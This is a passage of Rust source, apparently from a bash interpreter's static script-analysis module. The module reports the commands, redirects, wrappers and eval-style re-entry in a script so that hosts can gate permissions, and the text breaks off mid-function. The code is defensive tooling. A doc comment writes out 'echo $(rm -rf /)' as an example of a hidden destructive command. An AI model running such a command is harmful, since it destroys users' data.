//! Static, pre-execution introspection of a script.
//!
//! Decision: this is a narrow projection of the AST, not the AST. The parser's
//! types are internal and change with parser work; hosts that gate permissions
//! need a stable shape (see `knowledge/integrations/script-analysis.md`).
//! Decision: literal-or-null. A word that is not fully literal reports `None`
//! rather than a partial reconstruction — a half-expanded path reads like a
//! path but is not one, which is the exact trap this API removes.
//! Decision: advisory, but complete. THREAT[TM-ESC-032]: every command the
//! interpreter can dispatch from a script is either reported in `commands` or
//! makes the script opaque. Wrappers (`builtin`, `command`, `exec`, `env`,
//! `sudo`, `xargs`, `find -exec`, …) are resolved with the builtins' own
//! argument parsers and the wrapped command is reported as its own entry;
//! code stored as data (`trap`, `alias`, prompt variables, `${x@P}`,
//! `compgen -C`) and reparsed text (parameter operands, arithmetic
//! subscripts) is walked or flagged. Enforcement still stays with the builtin
//! registry, the network allowlist, the mount policy, and `before_tool`.
//! Decision: substitutions and function bodies are walked (and tagged via
//! [`CommandPlacement`]) rather than skipped, so `echo $(rm -rf /)` never looks
//! like a bare `echo`.

use crate::builtins::curl_args::{CURL, Curl, Opt, WGET, Wget, find_long, find_short};
use crate::error::Result;
use crate::interpreter::Interpreter;
use crate::interpreter::brace_expansion::BraceBudget;
use crate::parser::Parser;
use crate::parser::{
    AssignmentValue, Command, CommandList, CompoundCommand, ListOperator, ParameterOp, Redirect,
    RedirectKind, Script, SimpleCommand, Word, WordPart,
};
use std::collections::{HashMap, HashSet};

/// Maximum number of recorded commands plus redirects.
///
/// THREAT[TM-DOS-022]: parser depth and fuel already bound the AST; this bounds
/// the *output* so a pathological script cannot make a host allocate without
/// limit while deciding whether to run it.
pub const MAX_ANALYSIS_NODES: usize = 4096;

/// Commands that run another command named in their own arguments.
///
/// Decision: published as data rather than folded into
/// [`ScriptAnalysis::is_opaque`]. These are not opaque — the command they run
/// *is* statically visible — so flagging them would make every `env FOO=1 cmd`
/// prompt. Analysis resolves the ones bashkit runs (`builtin`, `command`,
/// `exec`, `env`, `timeout`, `nohup`, `nice`, `flock`, `sudo`, `busybox`, `stdbuf`,
/// `xargs`) with the builtins' own argument parsers and reports the wrapped
/// command as its own entry in [`ScriptAnalysis::commands`], so an allowlist
/// check over `commands` already covers it. When the wrapped command cannot
/// be located statically (a computed option or name), the script is reported
/// as dynamic.
///
/// Published because the alternative is every embedder hardcoding its own copy
/// and silently drifting from ours across releases. `is_command_wrapper` is the
/// supported way to ask.
///
/// Not listed: `time`, which is a Bash *keyword* — the parser already reports
/// the timed command as the command name, so there is no wrapper to see
/// through. Non-prefix runners (`find -exec`, `man`) are resolved too;
/// `awk` programs that run commands and `make` are reported as re-entry.
pub const COMMAND_WRAPPERS: &[&str] = &[
    "builtin", "busybox", "command", "doas", "env", "exec", "flock", "nice", "nohup", "setsid",
    "stdbuf", "sudo", "timeout", "xargs",
];

/// True when `name` runs another command named in its own arguments.
///
/// See [`COMMAND_WRAPPERS`] for the list and its limits.
pub fn is_command_wrapper(name: &str) -> bool {
    COMMAND_WRAPPERS.contains(&name)
}

/// Where a command sits in the script.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CommandPlacement {
    /// Runs when the script runs (possibly conditionally, e.g. an `if` branch).
    Direct,
    /// Inside `$(…)`, backticks, or a process substitution.
    Substitution,
    /// Inside a function definition — runs only if that function is called.
    FunctionBody,
}

impl CommandPlacement {
    /// Stable lowercase name, used by the language bindings.
    pub fn as_str(self) -> &'static str {
        match self {
            CommandPlacement::Direct => "direct",
            CommandPlacement::Substitution => "substitution",
            CommandPlacement::FunctionBody => "function_body",
        }
    }
}

/// Access mode implied by a redirect operator.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RedirectMode {
    /// `<`
    Read,
    /// `>`, `>|`, `&>`
    Write,
    /// `>>`
    Append,
}

impl RedirectMode {
    /// Stable lowercase name, used by the language bindings.
    pub fn as_str(self) -> &'static str {
        match self {
            RedirectMode::Read => "read",
            RedirectMode::Write => "write",
            RedirectMode::Append => "append",
        }
    }

    /// True for modes that can create or modify a file.
    pub fn is_write(self) -> bool {
        matches!(self, RedirectMode::Write | RedirectMode::Append)
    }
}

/// A simple command found by [`analyze`].
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct AnalyzedCommand {
    /// Command name, or `None` when it is not statically known
    /// (`$cmd`, `${arr[0]}`, `$(echo rm)`).
    pub name: Option<String>,
    /// One entry per argument; `None` when the argument is not fully literal.
    pub args: Vec<Option<String>>,
    /// Where the command sits.
    pub context: CommandPlacement,
    /// Names of prefix assignments (`FOO=1 cmd` → `["FOO"]`).
    pub assignments: Vec<String>,
}

impl AnalyzedCommand {
    /// True for a bare assignment (`FOO=1`), which names no command.
    ///
    /// Such a command reports `name == None` without being dynamic — nothing is
    /// hidden from analysis.
    pub fn is_assignment_only(&self) -> bool {
        self.name.is_none() && self.args.is_empty() && !self.assignments.is_empty()
    }

    /// Arguments as literals, or `None` if any argument is not statically known.
    pub fn literal_args(&self) -> Option<Vec<&str>> {
        self.args
            .iter()
            .map(|a| a.as_deref())
            .collect::<Option<Vec<_>>>()
    }
}

/// A file redirect found by [`analyze`].
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct AnalyzedRedirect {
    /// Target path, or `None` when it is not fully literal.
    pub path: Option<String>,
    /// Access mode implied by the operator.
    pub mode: RedirectMode,
}

/// Result of [`analyze`].
///
/// See [`script_analysis_guide`](crate::script_analysis_guide) for use cases.
#[derive(Debug, Clone, PartialEq, Eq, Default, serde::Serialize, serde::Deserialize)]
pub struct ScriptAnalysis {
    /// Every simple command, in source order.
    pub commands: Vec<AnalyzedCommand>,
    /// Every file redirect target, in source order.
    pub redirects: Vec<AnalyzedRedirect>,
    /// Function names the script defines.
    pub functions: Vec<String>,
    /// Some command name is not statically known.
    pub has_dynamic_commands: bool,
    /// Script contains `$(…)`, backticks, or process substitution.
    pub has_command_substitution: bool,
    /// Script runs code analysis cannot see: `eval`, `source`, `.`, a nested
    /// `bash`/`sh`, a script file by path, `make`, an `awk` program that runs
    /// commands, a `trap` action, an `alias` definition, a prompt variable
    /// (`PS4`) or `${x@P}`, a `compgen -C`/`-F` callback, or (from
    /// [`Bash::analyze`](crate::Bash::analyze)) a function, alias or nameref
    /// defined by an earlier call. The payload's commands are not in `commands`.
    pub has_interpreter_reentry: bool,
    /// Node budget hit — `commands` and `redirects` are incomplete.
    pub truncated: bool,
}

impl ScriptAnalysis {
    /// Distinct, statically known command names, in first-seen order.
    pub fn command_names(&self) -> Vec<&str> {
        let mut seen = Vec::new();
        for cmd in &self.commands {
            if let Some(name) = cmd.name.as_deref()
                && !seen.contains(&name)
            {
                seen.push(name);
            }
        }
        seen
    }

    /// Commands invoking `name`, in source order.
    pub fn commands_named<'a>(&'a self, name: &str) -> impl Iterator<Item = &'a AnalyzedCommand> {
        let name = name.to_owned();
        self.commands
            .iter()
            .filter(move |c| c.name.as_deref() == Some(name.as_str()))
    }

    /// True when the script hides work from static analysis: a dynamic command
    /// name, an interpreter re-entry (`eval`/`source`/nested `bash`), or a
    /// truncated walk.
    ///
    /// Hosts gating on an allowlist should prompt (or deny) whenever this is
    /// true, regardless of what `commands` contains.
    pub fn is_opaque(&self) -> bool {
        self.has_dynamic_commands || self.has_interpreter_reentry || self.truncated
    }

    /// Distinct [command wrappers](COMMAND_WRAPPERS) the script invokes, in
    /// first-seen order.
    ///
    /// Non-empty means some command name this script runs is one argument to
    /// the right of a name in [`command_names`](Self::command_names). A host
    /// gating on an allowlist must either walk those arguments or treat the
    /// script as it would an opaque one.
    pub fn command_wrappers(&self) -> Vec<&str> {
        self.command_names()
            .into_iter()
            .filter(|name| is_command_wrapper(name))
            .collect()
    }
}

/// Analyze a script with default parser limits.
///
/// Returns an error if the script does not parse. A parse error must not be
/// read as "no commands" — deny or prompt instead.
pub fn analyze(script: &str) -> Result<ScriptAnalysis> {
    reject_reserved_control_bytes(script)?;
    let ast = Parser::new(script).parse()?;
    let analysis = analyze_ast(&ast);
    validate_command_names(script, &analysis)?;
    Ok(analysis)
}

/// Analyze a script with explicit parser limits.
pub fn analyze_with_limits(
    script: &str,
    max_depth: usize,
    max_fuel: usize,
) -> Result<ScriptAnalysis> {
    analyze_in_shell(script, max_depth, max_fuel, false).map(|(analysis, _)| analysis)
}

/// [`analyze_with_limits`] for a shell that may already be `tracing`. Also
/// returns the functions of the script that every call by their name reaches.
pub(crate) fn analyze_in_shell(
    script: &str,
    max_depth: usize,
    max_fuel: usize,
    tracing: bool,
) -> Result<(ScriptAnalysis, Vec<String>)> {
    reject_reserved_control_bytes(script)?;
    let ast = Parser::with_limits(script, max_depth, max_fuel).parse()?;
    // THREAT[TM-INT-001]: the walk calls builtins' argument parsers. Running a
    // builtin catches its panics, so this must too: a host analyzes in its own
    // process. An error denies the script.
    let walk = || analyze_ast_with_limits(&ast, max_depth, max_fuel, tracing);
    let (analysis, functions) = std::panic::catch_unwind(std::panic::AssertUnwindSafe(walk))
        .map_err(|_| crate::error::Error::Internal("script analysis failed".to_string()))?;
    validate_command_names(script, &analysis)?;
    Ok((analysis, functions))
}

/// Decision: analysis rejects raw bytes used internally as lexer/expansion
/// sentinels. Execution still accepts them for Bash compatibility, but a host
/// permission gate must fail closed rather than observe a normalized name.
fn reject_reserved_control_bytes(script: &str) -> Result<()> {
    if script
        .chars()
        .any(|ch| matches!(ch, '\0' | '\x01' | '\x02' | '\u{1e}' | '\u{1f}'))
    {
        return Err(crate::Error::parse(
            "reserved control byte cannot be analyzed",
        ));
    }
    Ok(())
}

/// Fail closed if parser normalization inserts or reorders command-name
/// characters. Quote and escape removal may join spans, so this is an ordered
/// subsequence check rather than a substring check. ANSI-C quotes deliberately
/// decode escapes into characters absent from the source and are exempt.
fn validate_command_names(script: &str, analysis: &ScriptAnalysis) -> Result<()> {
    if script.contains("$'") {
        return Ok(());
    }
    let source = SourceCharacterIndex::new(script);
    for name in analysis
        .commands
        .iter()
        .filter_map(|command| command.name.as_deref())
    {
        if !source.contains_subsequence(name) {
            return Err(crate::Error::parse(
                "analysis produced a command name not derived from the script",
            ));
        }
    }
    Ok(())
}

/// Index once so validating each command cannot repeatedly scan a large input.
struct SourceCharacterIndex {
    positions: HashMap<char, Vec<usize>>,
}

impl SourceCharacterIndex {
    fn new(source: &str) -> Self {
        let mut positions: HashMap<char, Vec<usize>> = HashMap::new();
        for (position, character) in source.chars().enumerate() {
            positions.entry(character).or_default().push(position);
        }
        Self { positions }
    }

    fn contains_subsequence(&self, value: &str) -> bool {
        let mut next_position = 0;
        for character in value.chars() {
            let Some(positions) = self.positions.get(&character) else {
                return false;
            };
            let index = positions.partition_point(|&position| position < next_position);
            let Some(&position) = positions.get(index) else {
                return false;
            };
            next_position = position + 1;
        }
        true
    }
}

/// Analyze an already-parsed script.
pub(crate) fn analyze_ast(script: &Script) -> ScriptAnalysis {
    analyze_ast_with_limits(
        script,
        crate::parser::DEFAULT_MAX_AST_DEPTH,
        crate::parser::DEFAULT_MAX_PARSER_OPERATIONS,
        false,
    )
    .0
}

fn analyze_ast_with_limits(
    script: &Script,
    max_depth: usize,
    max_fuel: usize,
    tracing: bool,
) -> (ScriptAnalysis, Vec<String>) {
    let mut walker = Walker {
        may_trace: tracing,
        max_depth,
        max_fuel,
        ..Walker::default()
    };
    for command in &script.commands {
        walker.walk_top_level(command);
    }
    if walker.computed_write && walker.may_trace {
        walker.out.has_interpreter_reentry = true;
    }
    let functions = walker.reached_functions();
    (walker.out, functions)
}

/// True when a command hands a script back to the interpreter: `eval`,
/// `source`, `.`, a nested `bash`/`sh`, or `make` / `watch` (shell recipes).
///
/// The payload is a script — inline text (`bash -c '…'`), a file, or stdin — so
/// the commands it runs are invisible here even when the payload itself is a
/// literal. Every nested-shell invocation counts, rather than sniffing for
/// `-c`: flag-sniffing misses `bash $flags` and `bash script.sh`, and erring
/// toward "opaque" only ever costs a host one extra prompt.
///
/// Wrappers are resolved separately ([`Walker::wrapped_commands`]); this
/// sees the resolved name, so `builtin eval` and `sudo sh` both count.
fn is_interpreter_reentry(name: Option<&str>) -> bool {
    matches!(
        name,
        Some("eval" | "source" | "." | "bash" | "sh" | "make" | "gmake" | "watch")
    )
}

/// Best-effort literal text of a word: `Some` only when every part is literal.
fn literal_word(word: &Word) -> Option<String> {
    let mut out = String::new();
    for part in &word.parts {
        match part {
            WordPart::Literal(s) => out.push_str(s),
            _ => return None,
        }
    }
    // A `QuotedGlobWord` stores its quoted glob characters backslash-escaped;
    // report the text the command actually sees.
    if word.quoted && word.has_unquoted_glob {
        out = crate::parser::unescape_glob_literal(&out);
    }
    Some(out)
}

#[derive(Default)]
struct Walker {
    out: ScriptAnalysis,
    nodes: usize,
    /// Parser limits for operand strings the interpreter reparses at runtime
    /// (`${x:-$(cmd)}`), so analysis parses them under the same bounds.
    max_depth: usize,
    max_fuel: usize,
    /// Nesting of operand reparses; bounded like the parser's own depth.
    operand_depth: usize,
    /// Writes a variable whose name is computed (`read "$v"`, a nameref), so
    /// possibly `PS4`. That runs code only while tracing, so these two make a
    /// script opaque together: `local -n out=$1` alone stays transparent.
    computed_write: bool,
    /// May turn tracing on (`set -x`, `set $opts`).
    may_trace: bool,
    /// Words and bytes brace expansion has produced so far.
    brace_words: usize,
    brace_bytes: usize,
    /// See [`Walker::reached_functions`].
    definitions: Vec<Definition>,
    /// Names that `command f`, `exec f` or `unset f` keeps from reaching a
    /// function; `None` for all (`unset "$x"`).
    skipped: HashSet<Option<String>>,
}

/// A function that the script defines unless an error comes first.
struct Definition {
    name: String,
    /// How many of `ScriptAnalysis::commands` come before it.
    at: usize,
    /// Set if it counts only for the calls in this range of them.
    line: Option<std::ops::Range<usize>>,
}

/// THREAT[TM-DOS-022]: brace expansion multiplies text (`{1..9999}`), so one
/// analysis expands at most this much. A word past it counts as computed.
const MAX_BRACE_WORDS: usize = 4096;
const MAX_BRACE_BYTES: usize = 1024 * 1024;

impl Walker {
    /// Returns false once the node budget is spent.
    fn budget(&mut self) -> bool {
        if self.nodes >= MAX_ANALYSIS_NODES {
            self.out.truncated = true;
            return false;
        }
        self.nodes += 1;
        true
    }

    fn walk_commands(&mut self, commands: &[Command], ctx: CommandPlacement) {
        for command in commands {
            self.walk_command(command, ctx);
        }
    }

    /// Walks a command of the script itself and notes the functions that it
    /// surely defines: not those in an `if`, a subshell or `a && b`.
    fn walk_top_level(&mut self, command: &Command) {
        let Command::List(list) = command else {
            if let Command::Function(def) = command {
                self.define(&def.name, None);
            }
            return self.walk_command(command, CommandPlacement::Direct);
        };
        let known = self.definitions.len();
        // Where the definitions after the last other command begin.
        let mut start = None;
        let commands = std::iter::once(&*list.first).chain(list.rest.iter().map(|(_, c)| c));
        let ends = |i: usize| matches!(list.rest.get(i), None | Some((ListOperator::Semicolon, _)));
        for (i, command) in commands.enumerate() {
            let alone = (i == 0 || ends(i - 1)) && ends(i);
            if let Command::Function(def) = command
                && alone
            {
                self.define(&def.name, start);
                self.walk_command(command, CommandPlacement::Direct);
            } else {
                self.walk_command(command, CommandPlacement::Direct);
                start = Some(self.out.commands.len());
            }
        }
        // An error in `a` abandons the rest of `a; f() { :; }`, but not the
        // next line. So this `f` counts only for calls that come after `a` on
        // its own line: `a` may fail with a `g() { f; }` before it defined.
        let end = self.out.commands.len();
        for definition in &mut self.definitions[known..] {
            if let Some(line) = &mut definition.line {
                line.end = end;
            }
        }
    }

    /// Notes a function, for calls from `start` on its line if that is given.
    fn define(&mut self, name: &str, start: Option<usize>) {
        if crate::interpreter::function_name_is_refused(name) {
            return;
        }
        self.definitions.push(Definition {
            name: name.to_owned(),
            at: self.out.commands.len(),
            line: start.map(|start| start..start),
        });
    }

    /// Functions that every call by their name reaches.
    ///
    /// THREAT[TM-ESC-032]: a name that is neither a builtin nor a function at
    /// that moment runs a script file from `PATH`, which analysis cannot see.
    /// So a function counts only if it is surely defined, and if no call can
    /// come first: neither a direct one nor one in the body of a function that
    /// ran before the definition.
    fn reached_functions(&self) -> Vec<String> {
        if self.skipped.contains(&None) {
            return Vec::new();
        }
        let functions: HashSet<&str> = self.out.functions.iter().map(String::as_str).collect();
        // First and last call of each function, as indexes into `commands`.
        let mut calls: HashMap<&str, (usize, usize)> = HashMap::new();
        let mut first_run = usize::MAX;
        for (at, command) in self.out.commands.iter().enumerate() {
            if let Some(name) = command.name.as_deref()
                && functions.contains(name)
            {
                calls.entry(name).or_insert((at, at)).1 = at;
                if command.context != CommandPlacement::FunctionBody {
                    first_run = first_run.min(at);
                }
            }
        }
        let reached = self.definitions.iter().filter(|definition| {
            let Some(&(first, last)) = calls.get(definition.name.as_str()) else {
                return true;
            };
            let too_early = first < definition.at && first_run < definition.at;
            let line = definition.line.as_ref();
            !too_early
                && line.is_none_or(|line| line.contains(&first) && line.contains(&last))
                && !self.skipped.contains(&Some(definition.name.clone()))
        });
        reached.map(|definition| definition.name.clone()).collect()
    }

    fn walk_command(&mut self, command: &Command, ctx: CommandPlacement) {
        match command {
            Command::Simple(simple) => self.walk_simple(simple, ctx),
            Command::Pipeline(pipeline) => self.walk_commands(&pipeline.commands, ctx),
            Command::List(list) => self.walk_list(list, ctx),
            Command::Compound(compound, redirects) => {
                self.walk_compound(compound, ctx);
                self.walk_redirects(redirects, ctx);
            }
            Command::Function(def) => {
                if !self.out.functions.iter().any(|f| f == &def.name) {
                    self.out.functions.push(def.name.clone());
                }
                self.walk_command(&def.body, CommandPlacement::FunctionBody);
            }
        }
    }

    fn walk_list(&mut self, list: &CommandList, ctx: CommandPlacement) {
        self.walk_command(&list.first, ctx);
        for (_, command) in &list.rest {
            self.walk_command(command, ctx);
        }
    }

    fn walk_compound(&mut self, compound: &CompoundCommand, ctx: CommandPlacement) {
        match compound {
            CompoundCommand::If(cmd) => {
                self.walk_commands(&cmd.condition, ctx);
                self.walk_commands(&cmd.then_branch, ctx);
                for (condition, body) in &cmd.elif_branches {
                    self.walk_commands(condition, ctx);
                    self.walk_commands(body, ctx);
                }
                if let Some(else_branch) = &cmd.else_branch {
                    self.walk_commands(else_branch, ctx);
                }
            }
            CompoundCommand::For(cmd) => {
                self.check_variable_target(&cmd.variable);
                if let Some(words) = &cmd.words {
                    self.walk_words(words, ctx);
                }
                self.walk_commands(&cmd.body, ctx);
            }
            CompoundCommand::ArithmeticFor(cmd) => {
                self.check_arithmetic(&cmd.init);
                self.check_arithmetic(&cmd.condition);
                self.check_arithmetic(&cmd.step);
                self.walk_commands(&cmd.body, ctx);
            }
            CompoundCommand::While(cmd) => {
                self.walk_commands(&cmd.condition, ctx);
                self.walk_commands(&cmd.body, ctx);
            }
            CompoundCommand::Until(cmd) => {
                self.walk_commands(&cmd.condition, ctx);
                self.walk_commands(&cmd.body, ctx);
            }
            CompoundCommand::Case(cmd) => {
                self.walk_word_parts(&cmd.word, ctx);
                for item in &cmd.cases {
                    self.walk_words(&item.patterns, ctx);
                    self.walk_commands(&item.commands, ctx);
                }
            }
            CompoundCommand::Select(cmd) => {
                self.check_variable_target(&cmd.variable);
                self.walk_words(&cmd.words, ctx);
                self.walk_commands(&cmd.body, ctx);
            }
            CompoundCommand::Subshell(commands) | CompoundCommand::BraceGroup(commands) => {
                self.walk_commands(commands, ctx)
            }
            // Without its `"`, as it runs: `(( $"(cmd)" ))`.
            CompoundCommand::Arithmetic(expr) => {
                self.check_arithmetic(&crate::parser::arith_exec_text(expr))
            }
            CompoundCommand::Time(cmd) => {
                if let Some(format) = &cmd.format {
                    self.walk_word_parts(format, ctx);
                }
                if let Some(output) = &cmd.output {
                    self.walk_word_parts(output, ctx);
                }
                if let Some(command) = &cmd.command {
                    self.walk_command(command, ctx);
                }
            }
            CompoundCommand::Conditional(words) => self.walk_words(words, ctx),
            CompoundCommand::Coproc(cmd) => self.walk_command(&cmd.body, ctx),
        }
    }

    fn walk_simple(&mut self, simple: &SimpleCommand, ctx: CommandPlacement) {
        // Nested commands inside the name, arguments, and assignment values
        // (`$(…)`, `<(…)`) are recorded before the command itself, so the list
        // stays in source order.
        self.walk_word_parts(&simple.name, ctx);
        for arg in &simple.args {
            self.walk_word_parts(arg, ctx);
        }
        for assignment in &simple.assignments {
            match &assignment.value {
                AssignmentValue::Scalar(word) => self.walk_word_parts(word, ctx),
                AssignmentValue::Array(words) => self.walk_words(words, ctx),
            }
        }

        if !self.budget() {
            return;
        }

        // An assignment-only command (`FOO=1`) parses as a simple command whose
        // name word is empty. That is not a dynamic command — nothing is hidden
        // — so it reports `None` without setting the dynamic flag.
        let word = Arg::from_word(&simple.name);
        // A command name is not globbed.
        let mut name = if word.glob { word.shown } else { word.literal };
        let empty_name = name.as_deref() == Some("");
        if empty_name {
            name = None;
        }
        if name.is_none() && !empty_name {
            self.out.has_dynamic_commands = true;
        }
        for assignment in &simple.assignments {
            self.check_variable_target(&assignment.name);
            if let Some(index) = &assignment.index {
                self.check_arithmetic(index);
                self.walk_key(index, ctx);
            }
        }

        let args = self.argument_words(&simple.args);
        self.out.commands.push(AnalyzedCommand {
            name: name.clone(),
            args: args.iter().map(|a| a.shown.clone()).collect(),
            context: ctx,
            assignments: simple.assignments.iter().map(|a| a.name.clone()).collect(),
        });
        if let Some(name) = &name {
            self.inspect_command(name, &args, ctx, 0);
        }

        self.walk_redirects(&simple.redirects, ctx);
    }

    fn walk_redirects(&mut self, redirects: &[Redirect], ctx: CommandPlacement) {
        for redirect in redirects {
            let mode = match redirect.kind {
                // `<>` may create and overwrite the file: gate it as a write.
                RedirectKind::Output
                | RedirectKind::Clobber
                | RedirectKind::OutputBoth
                | RedirectKind::ReadWrite => RedirectMode::Write,
                RedirectKind::Append => RedirectMode::Append,
                RedirectKind::Input => RedirectMode::Read,
                // Fd duplication, here-documents and here-strings do not name a
                // file; their target is an fd number or inline text.
                RedirectKind::DupOutput
                | RedirectKind::DupInput
                | RedirectKind::HereDoc
                | RedirectKind::HereDocStrip
                | RedirectKind::HereString => {
                    self.walk_word_parts(&redirect.target, ctx);
                    continue;
                }
            };

            self.walk_word_parts(&redirect.target, ctx);
            if !self.budget() {
                return;
            }
            // `> {,f}` opens `f`, and a glob opens what it matches.
            let path = match self
                .argument_words(std::slice::from_ref(&redirect.target))
                .as_slice()
            {
                [target] if !target.glob => target.shown.clone(),
                _ => None,
            };
            self.out.redirects.push(AnalyzedRedirect { path, mode });
        }
    }

    /// The arguments `words` give a command: brace expansion adds and removes
    /// words before anything else runs, so `timeout {5,rm} f` runs `rm`.
    ///
    /// THREAT[TM-ESC-032]: uses the interpreter's own expander, like the
    /// wrappers use the builtins' own parsers.
    fn argument_words(&mut self, words: &[Word]) -> Vec<Arg> {
        let mut args = Vec::with_capacity(words.len());
        for word in words {
            if !word
                .parts
                .iter()
                .any(|p| matches!(p, WordPart::Literal(t) if t.contains('{')))
            {
                args.push(Arg::from_word(word));
                continue;
            }
            let mut budget = BraceBudget::new(
                MAX_BRACE_WORDS.saturating_sub(self.brace_words),
                MAX_BRACE_BYTES.saturating_sub(self.brace_bytes),
            );
            // Only literal text takes part, so a copy need not carry the code
            // in the other parts (`{1..999}$(…)`); it was walked already.
            let mut outline = word.clone();
            for part in &mut outline.parts {
                if !matches!(
                    part,
                    WordPart::Literal(_) | WordPart::CompoundAssignment { .. }
                ) {
                    let name = if may_be_many_words(part) { "@" } else { "" };
                    *part = WordPart::Variable(name.to_owned());
                }
            }
            let expanded = Interpreter::brace_expand_word_within(&outline, &mut budget);
            if budget.refused.is_some() {
                self.brace_words = MAX_BRACE_WORDS;
                args.push(Arg::unknown());
                continue;
            }
            let Some(expanded) = expanded else {
                args.push(Arg::from_word(word));
                continue;
            };
            self.brace_words += expanded.len();
            for word in &expanded {
                let arg = Arg {
                    // As for the interpreter, these are ordinary words.
                    assigns: false,
                    ..Arg::from_word(word)
                };
                self.brace_bytes += arg.shown.as_ref().map_or(0, String::len);
                args.push(arg);
            }
        }
        args
    }

    fn walk_words(&mut self, words: &[Word], ctx: CommandPlacement) {
        for word in words {
            self.walk_word_parts(word, ctx);
        }
    }

    /// Walk commands nested inside a word (`$(…)`, `<(…)`).
    ///
    /// A substitution inside a function body stays `FunctionBody`: it is still
    /// only reachable by calling the function.
    fn walk_word_parts(&mut self, word: &Word, ctx: CommandPlacement) {
        let nested = if ctx == CommandPlacement::FunctionBody {
            CommandPlacement::FunctionBody
        } else {
            CommandPlacement::Substitution
        };
        for (idx, part) in word.parts.iter().enumerate() {
            match part {
                WordPart::CommandSubstitution(commands) => {
                    self.out.has_command_substitution = true;
                    self.walk_commands(commands, nested);
                }
                WordPart::ProcessSubstitution { commands, .. } => {
                    self.out.has_command_substitution = true;
                    self.walk_commands(commands, nested);
                }
                WordPart::ArithmeticExpansion(expr) => self.check_arithmetic(expr),
                WordPart::CompoundAssignment { elements, .. } => {
                    for element in elements {
                        self.walk_word_parts(element, ctx);
                    }
                }
                // THREAT[TM-ESC-032]: operands are kept as source text and
                // reparsed by the interpreter when expanded (`${x:-$(cmd)}`),
                // so walk them the same way rather than skipping them.
                WordPart::ParameterExpansion {
                    name,
                    operator,
                    operand,
                    ..
                } => {
                    self.walk_element_key(name, ctx);
                    let quoted = Interpreter::part_is_quoted(word, idx);
                    self.walk_operand(operator, operand, quoted, ctx);
                    if matches!(operator, ParameterOp::AssignDefault) {
                        self.check_variable_target(name);
                    }
                    if let ParameterOp::ReplaceFirst {
                        pattern,
                        replacement,
                    }
                    | ParameterOp::ReplaceAll {
                        pattern,
                        replacement,
                    } = operator
                    {
                        // The anchor is not part of the pattern's text.
                        let pattern = pattern.strip_prefix(['#', '%']).unwrap_or(pattern);
                        self.walk_operand(operator, pattern, quoted, ctx);
                        self.walk_operand(operator, replacement, quoted, ctx);
                    }
                }
                WordPart::IndirectExpansion { operand, .. } => {
                    self.walk_reparsed(operand, Parser::parse_word_string_result, ctx);
                    // The indirection target is a runtime name; with a
                    // subscript it is evaluated arithmetically.
                    self.out.has_dynamic_commands = true;
                }
                WordPart::IndirectSuffix { suffix, .. } => {
                    self.walk_reparsed(suffix, Parser::parse_word_string_result, ctx);
                    self.out.has_dynamic_commands = true;
                    // `${!r@P}` runs what the value holds, as `${x@P}` does.
                    self.out.has_interpreter_reentry |= suffix.starts_with("@P");
                }
                // Subscripts and offsets are arithmetic.
                WordPart::ArrayAccess { index, .. } => {
                    self.check_arithmetic(index);
                    self.walk_key(index, ctx);
                }
                WordPart::Length(name) => self.walk_element_key(name, ctx),
                WordPart::Substring {
                    name,
                    offset,
                    length,
                } => {
                    self.walk_element_key(name, ctx);
                    self.check_arithmetic(offset);
                    if let Some(length) = length {
                        self.check_arithmetic(length);
                    }
                }
                // `${x@P}` expands the value as a prompt string, which runs
                // any `$(…)` in it: the payload is data, not script text.
                WordPart::Transformation { name, operator } => {
                    self.walk_element_key(name, ctx);
                    if *operator == 'P' {
                        self.out.has_interpreter_reentry = true;
                    }
                }
                // No wildcard: a new kind of word part must not compile until
                // somebody decides here whether it can run a command.
                WordPart::Literal(_)
                | WordPart::Variable(_)
                | WordPart::ArrayLength(_)
                | WordPart::ArrayIndices { .. }
                | WordPart::PrefixMatch { .. }
                | WordPart::BadSubstitution(_) => {}
            }
        }
    }
}

/// How deep [`Walker::inspect_command`] follows wrappers (`sudo env nice …`).
/// Past it the script is reported as dynamic.
pub(crate) const MAX_WRAPPER_DEPTH: usize = 16;

/// Variables whose value the interpreter later expands as a prompt string,
/// running any `$(…)` in it (`PS4` under `set -x`; the others in `bash -i`).
const PROMPT_VARIABLES: &[&str] = &["PS0", "PS1", "PS2", "PS4", "PROMPT_COMMAND"];

/// Builtins that take variable names whose subscripts are evaluated
/// arithmetically when the variable is assigned (`declare 'a[$(cmd)]=1'`).
const DECLARATION_BUILTINS: &[&str] = &["declare", "typeset", "local", "export", "readonly"];

/// One argument, as analysis sees it before expansion.
#[derive(Clone)]
struct Arg {
    /// Full text when it is known.
    literal: Option<String>,
    /// Text to report: `~` and a glob are shown as written.
    shown: Option<String>,
    /// Leading literal text, up to the first expansion.
    prefix: String,
    /// Unquoted expansion: may split into any number of words.
    splits: bool,
    /// Unquoted glob: becomes the names of any number of matching files,
    /// which the script can create (`: > ./-exec; find / -exe? …`).
    glob: bool,
    /// Name of a compound assignment argument (`declare -a x=(…)`).
    compound_name: Option<String>,
    /// `name=…`, which a declaration builtin takes as one word.
    assigns: bool,
}

impl Arg {
    fn from_word(word: &Word) -> Self {
        let shown = literal_word(word);
        let literal = shown.clone();
        let mut prefix = String::new();
        let mut splits = false;
        let mut compound_name = None;
        // `~` is `$HOME`, which the script can set: `HOME=PS4; read ~`.
        let tilde = matches!(shown.as_deref(), Some("~" | "~+" | "~-"));
        if tilde && unquoted_text(word, |text| text.starts_with('~')) {
            return Self {
                shown,
                splits: false,
                ..Self::unknown()
            };
        }
        let glob = word_globs(word);
        if glob && let Some(text) = &shown {
            let end = text
                .find(['*', '?', '[', '@', '!', '+'])
                .unwrap_or(text.len());
            return Self {
                prefix: text[..end].to_owned(),
                shown,
                glob,
                assigns: Interpreter::is_decl_assignment_word(word),
                ..Self::unknown()
            };
        }
        if literal.is_none() {
            // Only the literal run before the first expansion is a prefix.
            prefix = word
                .parts
                .iter()
                .map_while(|p| match p {
                    WordPart::Literal(t) => Some(t.as_str()),
                    _ => None,
                })
                .collect();
            for (i, part) in word.parts.iter().enumerate() {
                match part {
                    WordPart::Literal(_) => {}
                    WordPart::CompoundAssignment { name, .. } => {
                        compound_name = Some(name.clone());
                    }
                    _ => {
                        // The rule of field splitting, so `v="$a"$b` splits.
